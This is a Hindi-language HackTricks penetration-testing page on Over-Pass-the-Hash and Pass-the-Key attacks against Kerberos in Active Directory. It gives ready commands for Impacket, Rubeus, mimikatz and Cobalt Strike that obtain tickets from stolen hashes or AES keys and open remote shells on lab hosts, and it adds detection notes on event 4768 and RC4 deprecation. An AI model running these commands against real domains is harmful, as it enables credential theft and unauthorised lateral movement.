# <span class="translation-source-anchor" id="over-pass-the-hashpass-the-key"></span>ओवर पास द हैश/पास द की

{{#include ../../banners/hacktricks-training.md}}


## <span class="translation-source-anchor" id="overpass-the-hashpass-the-key-ptk"></span>ओवरपास द हैश/पास द की (PTK)

**ओवरपास द हैश/पास द की (PTK)** हमला उन परिवेशों के लिए बनाया गया है जहाँ पारंपरिक NTLM प्रोटोकॉल प्रतिबंधित है और Kerberos प्रमाणीकरण को प्राथमिकता दी जाती है। यह हमला Kerberos टिकट प्राप्त करने के लिए किसी उपयोगकर्ता के NTLM हैश या AES कुंजियों का लाभ उठाता है, जिससे नेटवर्क के भीतर संसाधनों तक अनधिकृत पहुँच संभव हो जाती है।

सटीक रूप से कहें तो:

- **ओवर-पास-द-हैश** का आमतौर पर अर्थ है **NT हैश** को **RC4-HMAC** Kerberos कुंजी के ज़रिए Kerberos TGT में बदलना।
- **पास-द-की** इसका अधिक सामान्य रूप है, जिसमें आपके पास पहले से कोई Kerberos कुंजी होती है, जैसे **AES128/AES256** , और आप उसी से सीधे TGT का अनुरोध करते हैं।

सुरक्षित किए गए परिवेशों में यह अंतर मायने रखता है: यदि **RC4 अक्षम है** या अब KDC द्वारा इसे मानकर नहीं चला जाता, तो **केवल NT हैश पर्याप्त नहीं होता** और आपको **AES कुंजी** (या उससे कुंजी निकालने के लिए स्पष्ट-पाठ पासवर्ड) की ज़रूरत होती है।

इस हमले को अंजाम देने के लिए, पहला कदम लक्षित उपयोगकर्ता के खाते का NTLM हैश या पासवर्ड हासिल करना है। यह जानकारी मिलने पर खाते के लिए टिकट ग्रांटिंग टिकट (TGT) प्राप्त किया जा सकता है, जिससे हमलावर उन सेवाओं या मशीनों तक पहुँच सकता है जिनकी अनुमति उपयोगकर्ता को है।

इस प्रक्रिया की शुरुआत निम्नलिखित कमांड से की जा सकती है:<sup>[[1]](#references)</sup>

```bash
python getTGT.py -dc-ip 10.10.10.10 jurassic.park/velociraptor -hashes :2a3de7fe356ee524cc9f3d579f2e0aa7
export KRB5CCNAME=/root/impacket-examples/velociraptor.ccache
python psexec.py jurassic.park/velociraptor@labwws02.jurassic.park -k -no-pass
```

AES256 की आवश्यकता वाले मामलों में, `-aesKey [AES key]` विकल्प का उपयोग किया जा सकता है:<sup>[[1]](#references)</sup>

```bash
python getTGT.py -dc-ip 10.10.10.10 jurassic.park/velociraptor -aesKey <AES256_HEX>
export KRB5CCNAME=velociraptor.ccache
python wmiexec.py -k -no-pass jurassic.park/velociraptor@labwws02.jurassic.park
```

`getTGT.py`, `-service <SPN>` के साथ **AS-REQ के ज़रिए सीधे सर्विस टिकट का अनुरोध** करने का भी समर्थन करता है। यह तब उपयोगी हो सकता है जब आपको अतिरिक्त TGS-REQ के बिना किसी विशिष्ट SPN के लिए टिकट चाहिए:

```bash
python getTGT.py -dc-ip 10.10.10.10 -aesKey <AES256_HEX> -service cifs/labwws02.jurassic.park jurassic.park/velociraptor
```

इसके अलावा, प्राप्त टिकट का उपयोग कई टूल के साथ किया जा सकता है, जिनमें `smbexec.py` या `wmiexec.py` शामिल हैं, जिससे हमले का दायरा बढ़ जाता है।

_PyAsn1Error_ या _KDC नाम नहीं ढूँढ़ पा रहा है_ जैसी समस्याएँ आमतौर पर Impacket लाइब्रेरी को अपडेट करने या IP पते के बजाय होस्टनेम का उपयोग करने से हल हो जाती हैं, जिससे Kerberos KDC के साथ संगतता सुनिश्चित होती है।

Rubeus.exe का उपयोग करने वाला एक वैकल्पिक कमांड क्रम इस तकनीक का एक और पहलू दिखाता है:<sup>[[1]](#references)</sup>

```bash
.\Rubeus.exe asktgt /domain:jurassic.park /user:velociraptor /rc4:2a3de7fe356ee524cc9f3d579f2e0aa7 /ptt
.\PsExec.exe -accepteula \\labwws02.jurassic.park cmd
```

यह तरीका **पास द की** वाले दृष्टिकोण जैसा है, जिसमें प्रमाणीकरण के लिए टिकट को सीधे अपने नियंत्रण में लेकर उसका उपयोग करने पर ध्यान दिया जाता है। व्यवहार में:

- `Rubeus asktgt` स्वयं **कच्चा Kerberos AS-REQ/AS-REP** भेजता है और इसके लिए **प्रशासक अधिकारों** की ज़रूरत नहीं होती, जब तक कि आप `/luid` से किसी अन्य लॉगऑन सत्र को लक्षित न करना चाहें या `/createnetonly` से अलग सत्र न बनाना चाहें।<sup>[[2]](#references)</sup>
- `mimikatz sekurlsa::pth` लॉगऑन सत्र में क्रेडेंशियल सामग्री पैच करता है और इसलिए **LSASS को छूता है**, जिसके लिए आमतौर पर स्थानीय प्रशासक या `SYSTEM` की ज़रूरत होती है; EDR के नज़रिए से इसकी गतिविधि भी अधिक स्पष्ट होती है।

Mimikatz के उदाहरण:

```bash
sekurlsa::pth /user:velociraptor /domain:jurassic.park /ntlm:2a3de7fe356ee524cc9f3d579f2e0aa7 /run:cmd.exe
sekurlsa::pth /user:velociraptor /domain:jurassic.park /aes256:<AES256_HEX> /run:cmd.exe
```

ऑपरेशनल सुरक्षा के अनुरूप रहने और AES256 का उपयोग करने के लिए, निम्नलिखित कमांड लागू की जा सकती है:

```bash
.\Rubeus.exe asktgt /user:<USERNAME> /domain:<DOMAIN> /aes256:HASH /nowrap /opsec
```

`/opsec` प्रासंगिक है, क्योंकि Rubeus द्वारा बनाया गया ट्रैफ़िक नेटिव Windows Kerberos ट्रैफ़िक से थोड़ा अलग होता है। यह भी ध्यान रखें कि `/opsec` का उद्देश्य **AES256** ट्रैफ़िक के लिए है; इसे RC4 के साथ इस्तेमाल करने के लिए आमतौर पर `/force` की ज़रूरत होती है, जिससे इसका अधिकांश उद्देश्य विफल हो जाता है, क्योंकि **आधुनिक डोमेन में RC4 का उपयोग अपने आप में एक मज़बूत संकेत है**।

## <span class="translation-source-anchor" id="detection-notes"></span>पता लगाने संबंधी टिप्पणियाँ

हर TGT अनुरोध DC पर **इवेंट `4768`** बनाता है। Windows के मौजूदा बिल्ड में इस इवेंट में पुराने लेखों में बताए गए विवरणों से अधिक उपयोगी फ़ील्ड होते हैं:

- `TicketEncryptionType` बताता है कि जारी किए गए TGT के लिए किस एन्क्रिप्शन प्रकार का उपयोग किया गया था। सामान्य मान **RC4-HMAC** के लिए `0x17`, **AES128** के लिए `0x11`, और **AES256** के लिए `0x12` हैं।<sup>[[3]](#references)</sup>
- अपडेट किए गए इवेंट `SessionKeyEncryptionType`, `PreAuthEncryptionType` और क्लाइंट द्वारा घोषित एन्कटाइप भी दिखाते हैं, जिससे **वास्तविक RC4 निर्भरता** को भ्रमित करने वाले पुराने डिफ़ॉल्ट से अलग पहचानने में मदद मिलती है।
- आधुनिक परिवेश में `0x17` दिखना इस बात का अच्छा संकेत है कि खाते, होस्ट या KDC फ़ॉलबैक पथ में अब भी RC4 की अनुमति है और इसलिए वह NT-हैश-आधारित Over-Pass-the-Hash के लिए अधिक अनुकूल है।

Microsoft नवंबर 2022 के Kerberos सख्तीकरण अपडेट के बाद से डिफ़ॉल्ट रूप में RC4 के इस्तेमाल को धीरे-धीरे कम कर रहा है, और मौजूदा प्रकाशित मार्गदर्शन यह है कि **Q2 2026 के अंत तक AD DCs के लिए RC4 को डिफ़ॉल्ट रूप से मान्य एन्कटाइप के तौर पर हटाया जाए**। आक्रामक दृष्टिकोण से, इसका अर्थ है कि **AES के साथ Pass-the-Key** तेजी से भरोसेमंद तरीका बन रहा है, जबकि पारंपरिक **केवल NT-हैश वाला OpTH** अधिक सुरक्षित परिवेशों में बार-बार विफल होता रहेगा।<sup>[[3]](#references)</sup>

Kerberos एन्क्रिप्शन प्रकारों और संबंधित टिकटिंग व्यवहार के बारे में अधिक जानकारी के लिए देखें:

{{#ref}}
kerberos-authentication.md
{{#endref}}

## <span class="translation-source-anchor" id="stealthier-version"></span>अधिक गोपनीय तरीका

> [!WARNING]
> हर लॉगऑन सत्र में एक समय में केवल एक सक्रिय TGT हो सकता है, इसलिए सावधान रहें।

1. Cobalt Strike से **`make_token`** का उपयोग करके एक नया लॉगऑन सत्र बनाएँ।
2. फिर, मौजूदा सत्र को प्रभावित किए बिना नए लॉगऑन सत्र के लिए TGT बनाने हेतु Rubeus का उपयोग करें।

Rubeus से ही एक अस्थायी **लॉगऑन प्रकार 9** सत्र का उपयोग करके ऐसा ही अलगाव प्राप्त किया जा सकता है:

```bash
.\Rubeus.exe asktgt /user:<USERNAME> /domain:<DOMAIN> /aes256:<AES256_HEX> /createnetonly:C:\Windows\System32\cmd.exe /show /ptt
```

इससे मौजूदा सत्र का TGT ओवरराइट नहीं होता और आम तौर पर टिकट को अपने मौजूदा लॉगऑन सत्र में इंपोर्ट करने से यह अधिक सुरक्षित है।

## <span class="translation-source-anchor" id="references"></span>संदर्भ

- [1] [Tarlogic - Kerberos (II): Kerberos पर हमला कैसे करें?](https://www.tarlogic.com/blog/how-to-attack-kerberos/)
- [2] [GhostPack - Rubeus (GitHub रिपॉज़िटरी)](https://github.com/GhostPack/Rubeus)
- [3] [Microsoft Learn - Kerberos में RC4 के इस्तेमाल का पता लगाएँ और उसका निवारण करें](https://learn.microsoft.com/en-us/windows-server/security/kerberos/detect-remediate-rc4-kerberos)

{{#include ../../banners/hacktricks-training.md}}

